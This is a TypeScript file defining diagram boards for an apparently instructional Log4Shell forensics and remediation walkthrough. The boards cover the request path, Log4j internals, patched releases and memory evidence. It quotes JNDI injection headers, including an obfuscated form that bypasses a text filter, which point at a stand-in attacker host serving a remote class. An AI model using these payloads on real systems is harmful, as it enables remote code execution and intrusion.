import type { Section3DKey } from '@/lib/section-3d-registry';
import type { TechnicalBoardDescriptor } from '@/lib/section-excalidraw-registry';
import { Board } from '@/components/excalidraw/board-kit';

const ID = 'log4shell-dfir';

/** A map: the request goes in at the top, the server answers outwards in the middle, the evidence lies at the bottom. */
const briefing = () =>
  new Board('l4b', 'Log4Shell: one header in, two connections out')
    .box('client', 'attacker', [40, 90, 260, 110], 'Attacker\n198.51.100.42', ['network', 'Attacker as a client', 'Internet', { address: '198.51.100.42', sends: 'header X-Api-Version' }, 'Sends one web request and then waits. Everything that follows is started by the server inside.'])
    .box('gw', 'gate', [500, 90, 300, 110], 'EDGE-GW-02\nNginx, text filter', ['network', 'EDGE-GW-02', 'Nginx reverse proxy', { 'plain text': '403', 'nested text': '200' }, 'Compares the header with one fixed text. The nested form is a different text and passes.'])
    .box('java', 'victim', [1000, 90, 320, 110], 'APP-JVM-01\njava 4418, Log4j 2.14.1', ['process', 'java, PID 4418', 'APP-JVM-01, 10.20.40.22', { library: 'log4j-core 2.14.1', runtime: 'Java 8u181' }, 'The billing service writes the header to its log. The log library evaluates it instead of only writing it.'])
    .box('jndi', 'code', [1000, 270, 320, 90], 'JndiLookup\nasks that address', ['api', 'JndiLookup.lookup()', 'log4j-core', { calls: 'JndiManager.lookup()', target: '198.51.100.42' }, 'This helper object fetches something from a directory in the network. Here the attacker chose the directory.'])
    .box('servers', 'attacker', [40, 270, 260, 90], 'LDAP 1389\nHTTP 8888', ['network', 'Two servers of the attacker', '198.51.100.42', { 'port 1389': 'names the class Job', 'port 8888': 'delivers /Job.class' }, 'The first server says what to load and from where. The second one delivers it.'])
    .box('sh', 'attacker', [1000, 440, 320, 86], '/bin/sh -c id\nPID 5102, UID 1001', ['process', '/bin/sh', 'Child of java', { ppid: '4418', user: 'billing' }, 'The downloaded class starts a shell with the rights of the service account.'])
    .box('logs', 'evidence', [500, 440, 300, 86], 'Zeek and auditd\nrecord what happens', ['detect', 'Evidence that a disguise cannot hide', 'Network sensor and host log', { Zeek: 'service ldap_tcp, then a .class file', auditd: 'sh with ppid 4418' }, 'Both record the behaviour of the server. It does not matter how the header was written.'])
    .note([40, 440, 380, 86], 'Two repairs: Log4j 2.17.1\nand no free way out', 'The firewall FW-EGRESS-01 stops new connections at once. The new library removes the cause: 2.17.1 for Java 8, 2.12.4 for Java 7, 2.3.2 for Java 6.')
    .link('client', 'gw', '1  header', { tone: 'attacker' })
    .link('gw', 'java', '2  forwards', { tone: 'gate' })
    .link('java', 'jndi', '3  evaluates', { tone: 'code' })
    .link('jndi', 'servers', '4  asks over LDAP, then loads /Job.class over HTTP', { tone: 'attacker' })
    .link('jndi', 'sh', '5  the class starts a shell', { tone: 'attacker' })
    .link('sh', 'logs', '6  recorded', { tone: 'evidence' })
    .done(ID, 'briefing', 'BOARD · OVERVIEW', 'The whole way on one page', 'One request in, two connections out, one shell, and the two logs that record it.', 'Point at a box to read what it does.');

/** Two rows, one per request, with the same three columns. */
const step1 = () =>
  new Board('l41', 'Step #1: the same filter, two texts')
    .text('r1', 40, 74, 'Request 1', 22, '#be123c')
    .box('t1', 'attacker', [40, 108, 380, 90], '${jndi:ldap://…', ['network', 'Header of request 1', 'X-Api-Version', { text: '${jndi:ldap://198.51.100.42:1389/a}' }, 'The plain form. It contains exactly the text that the filter knows.'], 24)
    .box('f1', 'gate', [600, 108, 300, 90], 'contains ${jndi: ?\nyes', ['detect', 'Text filter of EDGE-GW-02', 'Nginx configuration', { compares: 'one fixed text', result: 'match' }, 'The filter finds its text and refuses the request.'])
    .box('o1', 'evidence', [1060, 108, 260, 90], '403\nrequest ends here', ['network', 'HTTP 403', 'Nginx access.log', { time: '09:54:41 UTC' }, 'The server never sees this request. The log line still shows that somebody tried.'])
    .text('r2', 40, 226, 'Request 2', 22, '#be123c')
    .box('t2', 'attacker', [40, 260, 380, 90], '${${lower:j}ndi:ldap://…', ['network', 'Header of request 2', 'X-Api-Version', { text: '${${lower:j}ndi:ldap://198.51.100.42:1389/a}', inner: '${lower:j} means the letter j' }, 'The same order in a roundabout way. The word jndi does not appear in it.'], 24)
    .box('f2', 'gate', [600, 260, 300, 90], 'contains ${jndi: ?\nno', ['detect', 'Text filter of EDGE-GW-02', 'Nginx configuration', { compares: 'one fixed text', result: 'no match' }, 'The filter reads characters and does not evaluate them. So it finds nothing.'])
    .box('o2', 'victim', [1060, 260, 260, 90], 'goes on to\nAPP-JVM-01', ['network', 'Forwarded to port 8080', 'Nginx access.log', { status: '200, from the service', time: '09:55:01 UTC' }, 'The request reaches the billing service, which answers with 200 later. The status is not a verdict of the filter. Log4j works out the inner part and gets the forbidden text.'])
    .note([40, 410, 600, 100], 'ET rule 2034647 has the same limit:\nit also looks for the literal text', 'The public Suricata rule matches ${jndi:ldap:// in HTTP. It is useful for counting scans, but no hit does not prove that nothing came through.')
    .box('crs', 'evidence', [720, 410, 600, 100], 'CRS rule 1005 recognises ${ inside ${\nIt was not enabled here', ['detect', 'Rule 1005', 'OWASP Core Rule Set', { looks: 'for nested expressions', today: 'rule 944150' }, 'This rule looks at the form of the text and not only at one word. Even so, a filter remains only a first layer.'])
    .link('t1', 'f1', 'compare', { tone: 'gate' })
    .link('f1', 'o1', 'refuse', { tone: 'attacker' })
    .link('t2', 'f2', 'compare', { tone: 'gate' })
    .link('f2', 'o2', 'forward', { tone: 'victim' })
    .done(ID, 'step-1', 'BOARD · STEP #1', 'Why the second request passes', 'The filter compares characters. Log4j evaluates them. This difference is the gap.', 'Compare the two rows from left to right.');

/** A call stack from top to bottom, with the state of the text beside every call. */
const step2 = () => {
  const b = new Board('l42', 'Step #2: from a text to a connection');
  const rows = [
    ['conv', 'MessagePatternConverter.format()', 'raw', '${${lower:j}ndi:ldap://198.51.100.42:1389/a}', 'finds "${"', 'Writes the text of a log message. In 2.14.1 it first searches the message for "${". This search is the mistake.'],
    ['sub', 'StrSubstitutor.replace()', 'plain', '${jndi:ldap://198.51.100.42:1389/a}', 'inner part solved', 'Replaces expressions by their values, from the inside to the outside. The disguise disappears inside this call. The next two calls also happen before it returns.'],
    ['int', 'Interpolator.lookup()', 'key', 'key jndi  →  object JndiLookup', 'table entry found', 'Takes the word before the colon and looks it up in the table strLookupMap. The table says which helper is responsible.'],
    ['jndi', 'JndiLookup.lookup()', 'net', 'LDAP to 198.51.100.42, port 1389', 'connection opens', 'Hands the address to JndiManager. Java opens the connection to the server named in the text.'],
  ] as const;
  rows.forEach(([id, name, vid, value, mark, why], i) => {
    const y = 84 + i * 118;
    b.box(id, 'code', [40, y, 440, 70], name, ['api', name, 'log4j-core 2.14.1', { result: mark }, why]);
    b.box(vid, i === 3 ? 'attacker' : 'plain', [700, y, 620, 70], value, ['memory', 'Text at this point', 'java, PID 4418', { value }, `State of the text during ${name}: ${mark}.`]);
    b.link(id, vid, mark, { tone: 'code' });
    if (i) b.link(rows[i - 1][0], id, 'calls', { tone: 'code' });
  });
  return b
    .note([40, 540, 1130, 48], 'The log file has no line of this request yet, but Zeek already has the search for a in ldap_search.log.', 'Log4j builds the whole line in memory before it writes it. Zeek writes the search as soon as it is answered. The entry in conn.log follows when the connection ends.')
    .done(ID, 'step-2', 'BOARD · STEP #2', 'Four calls in one process', 'Left: the calls in the source code of 2.14.1. Right: what has become of the text at each point.', 'Read from top to bottom.');
};

/** A conversation between two sides: two questions from the inside, two answers from the outside. */
const step3 = () =>
  new Board('l43', 'Step #3: the server fetches the foreign code itself')
    .text('in', 40, 72, 'inside: APP-JVM-01', 20, '#0369a1')
    .text('out', 860, 72, 'outside: 198.51.100.42', 20, '#be123c')
    .box('ask', 'victim', [40, 106, 380, 110], 'java, PID 4418\nJava 8u181', ['process', 'java, PID 4418', 'Java 8u181', { asks: 'object a over LDAP' }, 'The process opens this connection itself. For the firewall it looks like ordinary outbound traffic.'])
    .box('ldap', 'attacker', [860, 106, 460, 110], 'LDAP server, port 1389\nclass name and javaCodeBase', ['network', 'LDAP answer', 'port 1389', { class: 'Job', javaCodeBase: 'http://198.51.100.42:8888/' }, 'The answer does not contain the object. It names a class and the web address where Java can load it.'])
    .box('load', 'victim', [40, 262, 380, 100], 'java, PID 4418\nloads and runs the class', ['process', 'Loading a class from outside', 'Java 8u181', { allowed: 'up to 8u190', refused: 'by default from 8u191 on' }, 'Old versions trust the address in the answer. Newer ones refuse, but attackers then use classes that are already installed.'])
    .box('http', 'attacker', [860, 262, 460, 100], 'HTTP server, port 8888\n/Job.class', ['network', 'Class file', 'port 8888', { file: '/Job.class, 1274 bytes', 'User-Agent': 'Java/1.8.0_181' }, 'An ordinary web download. Zeek writes it to http.log, together with the User-Agent of Java.'])
    .box('sh', 'attacker', [40, 410, 380, 72], '/bin/sh -c id, PID 5102', ['process', '/bin/sh', 'Child of PID 4418', { user: 'billing, UID 1001' }, 'The class starts a shell. The command id only prints the account and proves that commands work.'])
    .box('audit', 'evidence', [860, 410, 460, 72], 'auditd: syscall=59\nppid=4418  comm="sh"', ['detect', 'auditd', 'audit.log on APP-JVM-01', { syscall: '59, execve', ppid: '4418' }, 'The record holds the number of the parent, not its name. The process list tells that 4418 is java.'])
    .link('ask', 'ldap', 'question: object a', { at: 0.32, tone: 'victim' })
    .text('b1', 520, 150, 'answer: fetch class Job', 20, '#be123c')
    .link('load', 'http', 'GET /Job.class', { at: 0.32, tone: 'victim' })
    .text('b2', 540, 303, '200, the class file', 20, '#be123c')
    .link('ldap', 'ask', '', { at: 0.78, tone: 'attacker' })
    .link('http', 'load', '', { at: 0.8, tone: 'attacker' })
    .link('ask', 'load', 'follows the answer', { tone: 'victim' })
    .link('load', 'sh', 'starts', { tone: 'attacker' })
    .link('sh', 'audit', 'is recorded', { tone: 'evidence' })
    .note([40, 512, 1130, 48], 'Every connection starts inside. Nobody has to break in from outside.', 'A firewall that only looks at inbound connections sees nothing unusual. This is why step 4 closes the way out.')
    .done(ID, 'step-3', 'BOARD · STEP #3', 'Question, answer, download, shell', 'Every connection starts inside. Nobody has to break in from outside.', 'Follow the arrows from the top left.');

/** A row of releases, and below it the order of work. */
const step4 = () => {
  const b = new Board('l44', 'Step #4: which release repaired what');
  const releases = [
    ['r14', '2.14.1', 'searches\nevery message', 'attacker', 'All versions from 2.0-beta9 to 2.14.1 evaluate expressions in logged messages by default, except the repair releases for older Java versions (from 2.3.1 and from 2.12.2).'],
    ['r15', '2.15.0', 'message lookups\noff by default', 'gate', 'First repair. It was incomplete for some configurations, which became CVE-2021-45046.'],
    ['r16', '2.16.0', 'message lookups\nremoved, JNDI off', 'gate', 'The function that made the attack possible is gone from the code, and JNDI is disabled by default.'],
    ['r170', '2.17.0', 'no LDAP\nin JNDI', 'gate', 'JNDI no longer accepts LDAP addresses. The release also repairs an endless recursion, CVE-2021-45105.'],
    ['r171', '2.17.1', 'target version\nfor Java 8', 'evidence', 'Repairs one more flaw in the JDBC appender, CVE-2021-44832. CISA names 2.12.4 for Java 7 and 2.3.2 for Java 6.'],
  ] as const;
  releases.forEach(([id, v, what, tone, why], i) => {
    b.box(id, tone, [40 + i * 264, 90, 224, 130], `${v}\n${what}`, ['note', `Log4j ${v}`, 'Apache release', { change: what.replace('\n', ' ') }, why]);
    if (i) b.link(releases[i - 1][0], id);
  });
  return b
    .text('order', 40, 262, 'Order of work on a server that was already attacked', 24, '#1e293b')
    .box('deny', 'evidence', [40, 320, 284, 130], '1  FW-EGRESS-01\ndeny outbound\nby default', ['network', 'Outbound rule', 'FW-EGRESS-01', { default: 'deny', allowed: 'only listed targets' }, 'Stops new connections at once, even while the old library is running. Cut open connections as well. A list of forbidden ports is not enough, because the attacker chooses the port.'])
    .box('memory', 'evidence', [372, 320, 284, 130], '2  Save the memory\nof PID 4418\nas evidence', ['process', 'Memory of java, PID 4418', 'gcore', { why: 'the rebuild destroys it' }, 'The foreign class exists only in this memory. What is lost first is saved first.'])
    .box('build', 'evidence', [704, 320, 284, 130], '3  New image\nLog4j 2.17.1, new\npasswords and keys', ['process', 'Rebuild of APP-JVM-01', 'PID 6230', { library: 'log4j-core 2.17.1', secrets: 'all replaced' }, 'Foreign code ran on this server. An update alone would leave everything that this code may have changed.'])
    .box('proof', 'evidence', [1036, 320, 284, 130], '4  Same header again\nno new entry\nEGRESS-DENY', ['detect', 'Proof of the repair', 'FW-EGRESS-01 and version', { 'EGRESS-DENY': 'no new entry', version: '2.17.1' }, 'Send the test header again. The firewall must not report a new attempt. The unchanged text in the log is not enough: the old version also leaves it when the firewall blocks the lookup.'])
    .link('deny', 'memory', undefined, { tone: 'evidence' })
    .link('memory', 'build', undefined, { tone: 'evidence' })
    .link('build', 'proof', undefined, { tone: 'evidence' })
    .note([40, 486, 1130, 48], 'For a new project take a current release. 2.17.1 is the oldest one that repairs all four flaws.', 'This holds for Java 8. For Java 7 the version is 2.12.4, for Java 6 it is 2.3.2.')
    .done(ID, 'step-4', 'BOARD · STEP #4', 'Repair in the right order', 'Top: what each release changed. Bottom: what to do on a server that was already attacked.', 'Point at a release to read what it changed.');
};

/** Two columns with the same rows. The middle says whether they are equal. */
const memory = () =>
  new Board('l4m', 'Memory: the same table in two processes')
    .box('p1', 'attacker', [40, 84, 440, 80], 'java, PID 4418\nlog4j-core 2.14.1', ['process', 'java, PID 4418', 'Before the rebuild', { library: 'log4j-core 2.14.1' }, 'The attacked process. Its memory is saved before the server is rebuilt.'])
    .box('p2', 'evidence', [880, 84, 440, 80], 'java, PID 6230\nlog4j-core 2.17.1', ['process', 'java, PID 6230', 'After the rebuild', { library: 'log4j-core 2.17.1' }, 'The same service after the repair. It serves as the clean example.'])
    .box('k1', 'attacker', [40, 224, 440, 90], 'strLookupMap: key jndi\n6A 00 6E 00 64 00 69 00', ['memory', 'Key jndi', '0xC1A3F5D8, Java heap', { bytes: '6A 00 6E 00 64 00 69 00', text: 'jndi, two bytes per letter' }, 'The table connects a word with a helper object. This entry makes the attack possible. It is normal for 2.14.1 and no trace of the attacker.'])
    .box('k2', 'evidence', [880, 224, 440, 90], 'strLookupMap: no key jndi\nother keys are the same', ['memory', 'Missing key', '0xC1B22E10, Java heap', { 'still there': 'lower, upper, date, env', missing: 'jndi' }, 'The new version adds this key only when an administrator enables it with a system property.'])
    .box('u1', 'attacker', [40, 374, 440, 90], 'text in the heap:\nhttp://198.51.100.42:8888/', ['memory', 'Address of the foreign class', '0xC2F07B40, Java heap', { source: 'javaCodeBase of the LDAP answer' }, 'This text is a trace of the attacker. It names the server from which the class came.'])
    .box('u2', 'evidence', [880, 374, 440, 90], 'this text is not found', ['memory', 'Clean process', 'Java heap', { result: 'no hit' }, 'The new process never asked for an object, so it never received this address.'])
    .link('p1', 'p2', 'compare')
    .link('k1', 'k2', 'differs: shows the weakness', { tone: 'code' })
    .link('u1', 'u2', 'differs: shows the attack', { tone: 'attacker' })
    .note([40, 496, 1130, 48], 'Save the memory of the running process first, for example with gcore. A rebuild destroys it.', 'The address of the foreign class exists only in the memory of the attacked process and in the network records.')
    .done(ID, 'memory-forensics', 'BOARD · MEMORY', 'Two processes, two differences', 'One difference explains why the attack was possible. The other proves that it happened.', 'Read each row from left to right.');

export const LOG4SHELL_TECHNICAL_BOARDS: Partial<Record<Section3DKey, TechnicalBoardDescriptor>> = {
  briefing: briefing(),
  'step-1': step1(),
  'step-2': step2(),
  'step-3': step3(),
  'step-4': step4(),
  'memory-forensics': memory(),
};
